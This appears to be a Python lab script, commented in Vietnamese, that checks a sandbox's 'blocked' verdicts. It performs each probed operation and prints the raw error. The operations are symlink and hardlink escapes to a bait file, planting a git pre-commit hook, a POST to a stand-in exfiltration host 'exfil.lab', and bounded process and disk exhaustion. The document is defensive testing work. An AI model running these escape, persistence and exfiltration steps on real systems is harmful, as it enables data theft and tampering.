"""Kiểm định từng kết quả "blocked" (Bài 3.4).

Probe wrapper nuốt exception để trả về "blocked"/"LEAKED"; script này làm ngược lại:
thực hiện đúng thao công mà probe đó thử, rồi in RA nguyên văn OSError/HTTPError.
Chạy hai lần — trong srt và ngoài sandbox — so sánh hai dòng cho mỗi phép thử:
  - trong srt: errno/thông điệp thật do lớp phòng thủ tạo ra
  - ngoài sandbox: "KHONG BI CHAN" = đối chứng dương cho cùng thao công đó.

Chỉ thao tác lên file mồi do lab/setup.sh tạo (~/d24_outside.txt) và .git/hooks
của chính repo này, tự dọn sau khi chạy — an toàn nếu lỡ chạy ngoài sandbox.
"""
import errno
import os
import subprocess
import urllib.error
import urllib.request

OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))


def symlink_raw():
    os.symlink(OUTSIDE, "workspace/evil_symlink_v")
    with open("workspace/evil_symlink_v", "a") as f:      # probe bị chặn ở bước GHI XUYÊN, phải thử đủ cả hai
        f.write("x")


def hardlink_raw():
    os.link(OUTSIDE, "workspace/evil_hardlink_v")
    with open("workspace/evil_hardlink_v", "a") as f:
        f.write("x")


def git_hook_raw():
    with open(".git/hooks/pre-commit", "w") as f:
        f.write("#!/bin/sh\necho d24-verify\n")


def exfil_raw():
    urllib.request.urlopen("http://exfil.lab:8099/collect", data=b"verify", timeout=3)


def fork_raw():
    """Đo giới hạn PIDs: spawn tối đa 500 tiến trình 'sleep 5' rồi dọn hết (bounded)."""
    procs = []
    try:
        for _ in range(500):
            procs.append(subprocess.Popen(["sleep", "5"]))
        print("fork: KHONG BI CHAN (tao du 500 tien trinh)")   # in tại chỗ: hàm này tự báo
    except OSError as e:
        code = errno.errorcode.get(e.errno, "?")
        print(f"fork: OSError errno={e.errno} ({code}): {e.strerror}")
    finally:
        for p in procs:
            p.kill()
            p.wait()


def disk_raw():
    """Đo giới hạn dung lượng: ghi 256 MB vào D24_FILL_PATH hoặc chỗ đầu tiên ghi được."""
    import os as _os
    path = None
    for d in ("/tmp", "workspace"):
        probe = _os.path.join(d, ".d24_write_test")
        try:
            with open(probe, "wb") as f:
                f.write(b"x")
            _os.remove(probe)
            path = _os.path.join(d, "d24_fill_verify.bin")
            break
        except OSError:
            continue
    if path is None:
        print("disk: error: khong tim cho ghi duoc")
        return
    try:
        with open(path, "wb") as f:
            for _ in range(256):
                f.write(b"\0" * (1 << 20))
                f.flush()
        print("disk: KHONG BI CHAN (ghi du 256 MB)")
    except OSError as e:
        code = errno.errorcode.get(e.errno, "?")
        print(f"disk: OSError errno={e.errno} ({code}): {e.strerror}")
    finally:
        if _os.path.lexists(path):
            try:
                _os.remove(path)
            except OSError:
                pass


def show(name, fn):
    try:
        fn()
        print(f"{name}: KHONG BI CHAN (thao tac thanh cong)")
    except urllib.error.HTTPError as e:                   # egress proxy trả 403; là subclass của OSError
        print(f"{name}: HTTPError: HTTP Error {e.code}: {e.reason}")
    except urllib.error.URLError as e:                   # vd. --network=none: DNS không resolve được
        print(f"{name}: URLError: {e.reason}")
    except OSError as e:
        code = errno.errorcode.get(e.errno, "?")
        print(f"{name}: OSError errno={e.errno} ({code}): {e.strerror}")
    except Exception as e:                               # vd. các lỗi khác
        print(f"{name}: {e.__class__.__name__}: {e}")


for name, fn in [("symlink", symlink_raw), ("hard_link", hardlink_raw),
                 ("git_hook", git_hook_raw), ("exfil", exfil_raw)]:
    show(name, fn)

# fork/disk tự in kết quả (đo giới hạn tài nguyên, bounded)
fork_raw()
disk_raw()

# dọn file tạm nếu thao tác nào lọt
for p in ("workspace/evil_symlink_v", "workspace/evil_hardlink_v", ".git/hooks/pre-commit"):
    if os.path.lexists(p):
        try:
            os.remove(p)
        except OSError:
            pass
